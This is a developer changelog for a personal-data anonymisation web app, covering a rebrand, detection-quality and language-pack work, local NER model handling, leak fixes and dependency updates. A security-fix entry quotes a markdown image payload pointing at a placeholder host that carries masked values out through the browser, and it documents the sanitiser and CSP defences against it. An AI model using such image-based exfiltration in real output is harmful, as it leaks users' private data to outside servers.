# Changelog (dev)
<!-- changelog-format: 2 -->

Internal technical record. Public, end-user entries live in `/CHANGELOG.md`.

## [0.19.0-dev] - 2026-11-02

_Working version: 0.19.0-dev._

### Features

- TICGAL rebrand (design: Claude Design canvas, direction A "Veil" with the C "Swap" icon):
  - Logo: TICGAL Azul `#658bc5` disc with white two-way arrows. `src/components/AppMark.tsx` replaces the "A" tile in the app header, site header and legal pages; `public/favicon.svg` (was Vite's placeholder) is the same drawing. New token `--color-on-brand`.
  - Colours (`src/styles/tokens.css`): text is TICGAL Azul intenso `#2a5698` and darker shades (`--color-text` `#1f3f70`, `--color-text-muted` `#3f5f92`), accent `#2a5698`, borders Azul T `#a9c6e9`, new `--color-brand-light` (Azul C `#9bc9ed`). Dark theme accent is Azul C. `tokens.test.ts` AA checks pass unchanged.
  - Type: bundled webfonts in `src/styles/fonts.css` from `@fontsource-variable/urbanist`, `@fontsource-variable/inter`, `@fontsource/ibm-plex-mono` (5.3.0; CSS and woff2 only, no install scripts or runtime code, so hard rule 3 holds). Urbanist (stand-in for Nexa) for h1–h3 and the wordmark via new `--font-display`; Inter for text (latin + latin-ext); IBM Plex Mono for placeholders (latin). Hosted build serves them same-origin (CSP `font-src 'self'` unchanged); portable build inlines all five as `data:` URIs (+~190 kB raw).
  - `public/og-image.png` re-rendered in the new palette.
- Checks: `npm test`, `npm run lint`, `npm run build`, `npm run build:portable` (no external font URL left); landing and `/app` screenshotted from `vite preview`.
- Detection quality, plan `docs/plans/M06-02-Detection-quality-plan.md` (PR #18):
  - Evaluation harness: `src/core/eval/` — labelled corpus (8 gl, 3 es, 2 en documents, inline `{CAT|text}` markup, `CAT?` optional), pure leak-oriented scorer (`score.ts`: caught/partial/missed per category, over-flags), `scorecard.test.ts` writing `report.txt` and ratcheting `baseline.json` (`EVAL_UPDATE=1` to record an improvement).
  - Scores, rules only, app path (caught/total · over-flags). Before = `main` as the app called it (default es+en profile): gl 51/67 · 20, es 18/24 · 6, en 11/14 · 3. After: gl 66/67 · 1, es 23/24 · 0, en 14/14 · 1. Addresses 0/13 → 13/13 fully hidden.
  - Root cause found on the way: `App.tsx` called `anonymize()` without a profile, so the Galician pack never ran in the app. New `autoDetectionProfile()` (`langDetect.ts`) is passed by the three App call sites and used by the scorecard; `documentLanguages()` now pairs `es`/`gl` (a Galician contract scored as Spanish only).
  - `detectAddresses`: whole Iberian addresses — lower-case street types, particles, comma before number, `km`/`s/n`, floor/door tail, multi-word locality; extra street types (Estrada, Lugar, Travesía, Rolda, Paseo…); UK number-first form with street suffix and postcode (overlap with the US form dropped).
  - Lexicons: shared institution heads (Departamento, Servicio, Hospital, Centro de Salud, Juzgado, Registro, Caja, CEIP/IES…; not Instituto/Universidad/Concello/Deputación, which stay COMPANY by design per `multilanguage.test.ts`), legal heads Decreto/Código; Galician pack gains titles, structure heads, Lei/Orde/Regulamento, Galician institutions and `do/da/dos/das` continuations; EN gains Department/Court/…, `The`, job titles.
  - `detectNames`: ALL-CAPS heading leftovers starting with a connective (`DE …`, `AL …`) rejected; numbered clauses (`I. Que`) rejected; label-colon rejection only at line start (`for Tom Ellis: his…` was dropped).
  - `detectIdCodes`: bare 1–2 digit values after `nº` are ordinals, not IDs.
  - New `src/core/nameMentions.ts`: salutation/honorific single names (`Ola Iria,`, `Dr. Suárez`, `o señor Costas`) and later standalone mentions of found names (one linear pass, confidence 0.5, `RUNG.NAME`).
  - PDF: `joinWrappedLines()` rejoins words hyphenated across lines (soft hyphen always; hard hyphen before lower case; kept before a capital as a compound surname).
  - NER: `chunkText()`/`mergeChunkEntities()` in `src/core/ner.ts`; the worker runs 800-char windows with 150-char overlap instead of one call that transformers.js truncated at 512 tokens. Not yet measured in a browser.
  - Review follow-up: `propagateNameMentions` is seeded from `arbitrateSpans(candidates)`, not raw candidates, so a NAME candidate inside a shielded institution or a company no longer flags later words (`CEIP Rosalía de Castro` … `barrio de Castro`). `entities.ts` reads name particles from `LEGACY_LEXICON` instead of `detectors.ts`, which removes the `detectors → span → entities → detectors` import cycle this would have created.
  - Review follow-up, NER limits: `nerClient.ts` refused text over 100,000 characters while `nerLimits.ts` only asked for confirmation above 200,000, so the confirmation offered a run that then failed. Now `NER_MAX_CHARS` 100,000 (shared) and `NER_LONG_DOCUMENT_CHARS` 25,000. The 180 s whole-run timeout (which included the model download and, since chunking, ~150 inferences) is an idle timeout: the worker posts a `chunk` message per window and the client rearms on every message (`NER_IDLE_TIMEOUT_MS`).
  - Known gaps: bare given names in prose (`Falei con Roi`), region inside a law title (`… de Galicia`), head-final English acts (`Tenant Act`).

- M6 stack landed on current `main` (draft PR #20; consolidates the stacked drafts #10–#14, which were 34 commits behind), plan `docs/plans/m6-language-packs.md`:
  - P26 Language & region step: detected languages as pre-ticked chips, jurisdiction checkboxes defaulted from them, pinned choice persisted (`anonymaizer.pinnedProfile`); `src/core/profileSelection.ts` (`suggestProfile`) replaces the temporary `autoDetectionProfile()` calls in `App.tsx`.
  - P28/P41 packs: `src/core/packs/pt.ts`, `ca.ts`, `eu.ts` with detection profiles; PT jurisdiction (NIF mod-11, Cartão de Cidadão, +351 phones, streets and postal codes; `src/core/ptIds.ts`); ca/eu under ES. Word lists are author-written, not native-reviewed. `langDetect.ts` keeps the gl/es pairing from M06-02 and now reports any language that has a pack.
  - P38 local-model runtime: offset alignment and adjacent-span joining, low-confidence arbitration, self-hosted onnxruntime (no CDN), retryable loads, cache-write reporting, `nerCoverage`.
  - P39 `src/core/nerModels.ts`: pinned registry with per-model label policy and thresholds (`bert-base-ner` standard, `nym-pii-small` experimental, `nym-pii-large` not offered), evaluation fixtures, `scripts/ner-eval.mts`, `scripts/ner-bench*`.
  - P40 `NerToggle`: model chooser, opt-in showing the download size, remembered choice, verified package import, retry/cancel/delete. M06-01 gate D (offline cold/warm browser run) is still not green.
  - Merge decisions: one chunker only. `chunkText()`/`mergeChunkEntities()` from M06-02 stay; the stack's `planNerWindows`/`reconcileNerEntities`/`offsetNerEntities` and their tests were removed. Kept from P38: a worker guard that measures each chunk with the model's own tokenizer and shrinks the chunk size in 30 % steps (floor 100 characters) when a chunk exceeds the token window; it has no unit test (worker-only). Limits stay at `NER_LONG_DOCUMENT_CHARS` 25,000 / `NER_MAX_CHARS` 100,000 (the stack had 200,000). Progress now arrives as `chunk` messages. `App.test.ts` mocks `window.confirm` because the toggle asks before downloading.
  - Hard rule 2: the whole `NerToggle` is rendered only where `modelDownloadAllowed()` is true, so the P40 package import is not reachable on the portable build or local copies. Open owner decision.
  - No new dependencies; `package-lock.json` identical to `main`.
  - Checks: `npm test` (82 files, 839 tests), lint, `build`, `build:portable`. Headless Chrome 157 (Playwright): Spanish and Portuguese samples get the right suggested profile and placeholders (PT NIF detected), a pinned pack survives a reload, preview and portable do not offer the model and make no foreign request (portable: none at all), the dev server shows the chooser and the confirmation names model and size; nothing was downloaded. Not checked: the download itself and the multilingual model, Detailed mode, Catalan/Basque detection in a browser, mobile width, dark theme.
  - Known: the model chooser in the Settings drawer is unstyled (browser-default fieldset, radios wrapping mid-line). `Mi DNI es …` flags `Mi DNI` as a NAME; same on `main` before the merge.

### Bugs

- Name leak with the model on (PR #23). Found in the P42 browser run: with nym-pii-small, 8 occurrences of "Brais Taboada Lema" in a 150k document were partly unmasked; rules alone masked all. Two causes:
  - Arbitration drops a losing span whole. A confident model span inside a longer rule NAME ("Brais" inside "Brais Taboada Lema", `RUNG.NER` 5.5 beats `RUNG.NAME` 6) displaced it and left "Taboada Lema" covered only by a disabled low-confidence span or nothing. New `dropNerSpansInsideRuleSpans()` (`anonymize.ts`) drops model spans strictly inside a longer enabled, non-shield rule span before arbitration; equal or wider model spans still supersede (sorted rules + prefix max end, binary search, no quadratic scan).
  - `buildMappings` took `enabled` from the first occurrence of a text, so a disabled `NER_LOW` "Taboada" turned off later confident occurrences. A mapping is now enabled if any of its spans is, with that span's confidence and source.
  - Tests in `anonymize.test.ts` and `span.test.ts`. Node repro with the real nym-small model (pinned 4348999) over the same 150k generated document: 0 occurrences of any of the five names left (was 2 in the first 20k before the fix; rules only: 0 both times). `ner-eval` not re-run (needs BERT); the fix can lower nym-small's exact-span precision where the rule span is wider (e.g. "Yesterday Brais Taboada Lema", a rules-only over-match).
- Full project review, plan `docs/plans/done/M06-03-Review-fixes-plan.md` (PR #19). Findings came from reading the code; the portable build was also loaded in headless Chrome.
  - Merge leak: `handleMerge` in `App.tsx` built the merged entry as `{ ...first, variants }`, keeping only the first entry's `occurrences`. `applyEnabledMappings` replaces by occurrence when every mapping has them, so the other merged values were written back in clear. Split and merge moved to pure `src/core/mappingEdits.ts` (`splitMapping`, `mergeMappings`) with tests; merge concatenates occurrences (or drops them all if any entry has none, which selects the text-search path), split assigns occurrences by surface spelling instead of dropping them.
  - Remote resources in the restored view: `DOMPurify.sanitize()` defaults keep `<img src>`, `<video>`, `<style>` and `style="…url()"`. A reply with `![](https://host/?q=[[NAME_001]])` was restored and then requested by the browser. New `src/lib/sanitizeHtml.ts` (`sanitizeRenderedHtml`): private DOMPurify instance, HTML profile only, resource-loading tags and attributes forbidden, `<img>` replaced by its alt text. Test runs in the jsdom project (`vitest.config.ts`), since DOMPurify is a no-op without a DOM.
  - Portable CSP: the hosted build's `_headers` CSP never applied to `dist-portable/index.html`. `scripts/portableBuild.ts` now injects a `<meta http-equiv="Content-Security-Policy">` (`PORTABLE_CSP`: `img-src 'self' data: blob: file:`, `media-src`/`object-src`/`frame-src`/`form-action`/`base-uri` `'none'`, `font-src 'self' data:`). No script/worker/connect directives on purpose. Checked in headless Chrome 157 from `file://`: app renders, no exceptions, a remote `<img>` raises `securitypolicyviolation`, a `data:` image loads.
  - Hard rule 2: `modelDownloadAllowed()` had no caller, so every build showed `NerToggle`. `App.tsx` now renders it only when allowed and `handleNerToggle` refuses otherwise; pure `modelDownloadAllowedAt()` is tested. `.env.development` sets `VITE_ALLOW_MODEL_DOWNLOAD=1` for `npm run dev` only.
  - Persistence: `remembered()` (`src/lib/retention.ts`) required `anonymaizer.rememberDocument`/`rememberRules` to be `'true'`, which only `setRemembered()` writes and only tests call (the M9 opt-in UI was reverted in `b9b8a34`). So `saveSession` and `saveDictionaryRules` never wrote, `loadStep` always returned `ingest`, and a session stored by an older version was reloaded forever without being overwritten. Now true unless the key is `'false'` (user decision: save by default; M09-01 tasks 04/12 own the opt-in UI). Checked in headless Chrome against `vite preview`: session, rules and step keys written, document and mappings back after reload, no remote request.
  - Deferred to launch (user decision): consent banner, cookie and privacy drafts still name GA4/Metricool although `src/lib/analytics.ts` sends nothing; see the plan's task 5.
  - `src/core/export/textExport.ts`: exported HTML uses `--color-text`, `--color-accent-subtle`, `--color-mark-text` values instead of the pre-rebrand purple.

### Maintenance

- `.github/workflows/ci.yml`: lint, tests, both builds and `scripts/check-no-analytics.sh` on pull requests and pushes to `main` (`deploy.yml` is manual-only since 2026-10-07, so nothing ran them).

## [0.18.6] - 2026-11-01

### Bugs

- Dependabot/npm audit sweep, one commit per step (draft PR #16):
  - `dompurify` 3.4.16 -> 3.4.17: critical alert #28 plus GHSA-cg2g-xh64-v4q7, GHSA-mrv2-3pqr-j5jr, GHSA-c6gr-qvv4-5v3f.
  - `vite` ^8.3.0 -> ^8.3.5 (lock 8.3.5): alerts #20-25 (dev-server only); supersedes Dependabot PR #9.
  - `vitest` ^5.0.1 -> ^5.0.3 (lock 5.0.5): pulls `@vitest/mocker` 5.0.5, alerts #26-27 (dev-only).
  - `postal-mime` ^3.0.0 -> ^4.2.0: quadratic CPU on RFC 2047 headers (DoS, GHSA-f2hq-32vh-53cc). 4.x breaking changes: whitespace kept when unfolding headers, first-wins for duplicated single-value headers, `to`/`cc`/`bcc`/`replyTo` in document order. None broke the `.eml` tests, but 4.x now returns header-less plain text as `text` instead of an empty shell, so `src/lib/parsers/eml.ts` additionally rejects input with zero parsed headers (test "throws an error naming the file when the bytes are not a message").
  - `npm audit fix` for the remaining dev-only transitive advisories: `happy-dom` 21.0.4, `undici` 8.12.3 (via jsdom).
- Node 24 move landed separately on main (PR #15); this branch only adds the Podman dev image bump to `node:24-alpine` (`~/containers/anonymaizer`) and verification on Node 24.
- `package.json` `allowScripts` explicitly denies the install scripts of `protobufjs` (cosmetic version-scheme warning) and `onnxruntime-node` (binary download, would break hard rule 3); silences npm 11's unapproved-script warning. `npm ci` is now warning-free and tests pass.
- postal-mime 4.2.0 source checked: no fetch/XHR/network code (hard rule 3).
- Checks per step: `npm test`, `npm run lint`, `npm run build`; `build:portable` after dompurify and postal-mime. `npm audit`: 0 vulnerabilities.
